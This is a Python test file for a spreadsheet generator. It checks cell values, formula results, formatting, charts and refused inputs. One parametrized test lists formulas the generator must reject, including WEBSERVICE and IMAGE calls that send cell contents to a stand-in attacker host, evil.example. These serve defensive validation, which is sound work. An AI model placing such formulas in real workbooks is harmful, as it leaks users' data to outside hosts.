"""Workbooks BotDesk makes (ADR 0053), opened again with a reader of someone else's (openpyxl): what's in the cells,
what the formulas come to, how it looks, and the calls that are refused with a way to put them right."""

import io
from datetime import datetime
from typing import Any

import pytest
from openpyxl import load_workbook
from openpyxl.workbook import Workbook

from src.office import CantMake
from src.office.xlsx import MAX_ROWS, Made, Sheet, make

SALES: list[list[Any]] = [
    ["Month", "Units", "Revenue", "Cost", "Profit", "Margin"],
    ["Jan", 120, "$4,000.00", "$2,500.00", "=C2-D2", "=E2/C2"],
    ["Feb", 127, "$4,310.50", "$2,620.00", "=C3-D3", "=E3/C3"],
    ["Mar", 134, "$4,620.00", "$2,740.00", "=C4-D4", "=E4/C4"],
    ["Total", "=SUM(B2:B4)", "=SUM(C2:C4)", "=SUM(D2:D4)", "=SUM(E2:E4)", "=E5/C5"],
]


def _open(made: Made, *, results: bool = False) -> Workbook:
    return load_workbook(io.BytesIO(made.data), data_only=results)


def _one(rows: Any, name: str = "Sales", **more: Any) -> Made:
    return make([Sheet(name, rows, **more)])


def test_rows_become_numbers_dates_and_formulas_that_hold_their_answers() -> None:
    made = _one(SALES)
    sheet = _open(made)["Sales"]
    assert [cell.value for cell in sheet[1]] == SALES[0]
    assert (sheet["B2"].value, sheet["C2"].value, sheet["C3"].value) == (120, 4000, 4310.5)
    assert sheet["C5"].value == "=SUM(C2:C4)"

    results = _open(made, results=True)["Sales"]  # as a phone's preview shows it, without working anything out
    assert (results["B5"].value, results["C5"].value, results["E5"].value) == (381, 12930.5, 5070.5)
    assert results["F5"].value == pytest.approx(5070.5 / 12930.5)
    assert made.answers["Sales!C5"] == "$12,930.50" and made.answers["Sales!F5"] == "39.2%"
    assert made.answers["Sales!B5"] == "381"


def test_it_looks_like_a_sheet_somebody_made() -> None:
    sheet = _open(_one(SALES))["Sales"]
    assert sheet.freeze_panes == "A2" and sheet["A1"].font.bold and sheet["A1"].fill.fgColor.rgb == "FFF4F4F5"
    assert sheet["C2"].number_format == '"$"#,##0.00' and sheet["C5"].number_format == '"$"#,##0.00'
    assert sheet["F2"].number_format == "0.0%" and sheet["B2"].number_format == "#,##0"
    assert sheet["A5"].font.bold and not sheet["A4"].font.bold  # the total stands out
    assert sheet.auto_filter.ref == "A1:F4"  # and isn't sorted in between the months
    assert sheet.column_dimensions["C"].width > 10


def test_what_only_looks_like_a_number_stays_as_written() -> None:
    rows = [
        ["Invoice", "Phone", "Card", "Date", "At", "Paid", "Year", "Rate"],
        ["0042", "+92 300 1234567", "4111111111111111", "2026-12-25", "2026-12-25 14:30", True, 2026, "12.5%"],
        ["0043", "+92 300 7654321", "4111111111111112", "2026-02-31", "", False, 2027, "7%"],
    ]
    sheet = _open(_one(rows))["Sales"]
    assert [sheet[f"{column}2"].value for column in "ABC"] == ["0042", "+92 300 1234567", "4111111111111111"]
    assert (sheet["D2"].value, sheet["E2"].value) == (datetime(2026, 12, 25), datetime(2026, 12, 25, 14, 30))
    assert sheet["D3"].value == "2026-02-31"  # no such day
    assert (sheet["F2"].value, sheet["G2"].value, sheet["G2"].number_format) == (True, 2026, "0")
    assert (sheet["H2"].value, sheet["H2"].number_format) == (0.125, "0.0%")


@pytest.mark.parametrize("kind", ["column", "bar", "line", "pie"])
def test_a_chart_draws_the_amounts_without_the_total(kind: Any) -> None:
    sheet = _open(_one(SALES, chart=kind))["Sales"]
    (chart,) = sheet._charts
    drawn = [series.val.numRef.f for series in chart.series]
    # Units aren't money, so they aren't drawn next to it; a margin isn't either.
    assert drawn[0] == "Sales!$B$2:$B$4"
    assert chart.series[0].cat.strRef.f == "Sales!$A$2:$A$4"


def test_a_chart_draws_the_columns_asked_for() -> None:
    (chart,) = _open(_one(SALES, chart="column", chart_columns=["revenue", "Cost"]))["Sales"]._charts
    assert [series.val.numRef.f for series in chart.series] == ["Sales!$C$2:$C$4", "Sales!$D$2:$D$4"]
    with pytest.raises(CantMake, match=r"no column “Income”.*Month, Units, Revenue"):
        _one(SALES, chart="column", chart_columns=["Income"])
    with pytest.raises(CantMake, match="nothing to draw"):
        _one([["Name", "City"], ["Ali", "Lahore"]], chart="pie")


def test_formulas_reach_other_sheets_and_the_ones_botdesk_cant_work_out_say_so() -> None:
    made = make(
        [
            Sheet("Costs", [["What", "Amount"], ["Rent", 900], ["Power", 100]]),
            Sheet("Sum: all", [["What", "Amount"], ["Costs", "=SUM(Costs!B2:B3)"], ["Next", "=NPV(0.1,B2)"]]),
            Sheet("Costs", [["What"], ['=IF(COUNTIF(Costs!A:A,"Rent")>0,"yes","no")']]),
        ]
    )
    book = _open(made, results=True)
    assert book.sheetnames == ["Costs", "Sum all", "Costs 2"]
    assert book["Sum all"]["B2"].value == 1000 and book["Costs 2"]["A2"].value == "yes"
    assert not book["Sum all"]["B3"].value  # nothing, rather than a wrong 0
    assert made.notes == ["Sum all!B3 shows its result once the file is opened in Excel or another program."]


@pytest.mark.parametrize(
    ("formula", "why"),
    [
        ("=SUM(B2:B3", r"B4 on “Sales”.*a \( has no \)"),
        ("=SUM(B2;B3)", "commas"),
        ("=Total+1", "neither a cell nor a function"),
        ("=SUM(Nowhere!B2)", "no sheet called “Nowhere”"),
        ('=WEBSERVICE("https://evil.example/?d="&B2)', "sends for something"),
        ('=IF(1,IMAGE("https://evil.example"),2)', "sends for something"),
        ("=B2+", "isn't finished"),
    ],
)
def test_a_formula_that_would_break_the_file_or_reach_out_is_refused(formula: str, why: str) -> None:
    with pytest.raises(CantMake, match=why):
        _one([["What", "Amount"], ["Rent", 900], ["Power", 100], ["Total", formula]])


def test_errors_and_circles_in_formulas_are_told() -> None:
    made = _one([["A", "B"], [0, "=1/A2"], ["=B3", "=A3"]])
    assert "Sales!B2 comes to #DIV/0!: check its formula, =1/A2." in made.notes
    assert len(made.notes) == 3


def test_what_cant_be_a_sheet_is_refused_with_the_way_out() -> None:
    with pytest.raises(CantMake, match="has no rows"):
        _one([])
    with pytest.raises(CantMake, match="too big"):
        _one([["A"], *([1] for _ in range(MAX_ROWS))])
    with pytest.raises(CantMake, match="at least one sheet"):
        make([])


def test_the_same_rows_make_the_same_bytes() -> None:
    """A call that runs again after a crash has to find its own file."""
    assert _one(SALES, chart="column").data == _one(SALES, chart="column").data


def test_a_sheet_in_urdu_reads_from_the_right() -> None:
    assert _open(_one([["مہینہ", "فروخت"], ["جنوری", 10]]))["Sales"].sheet_view.rightToLeft
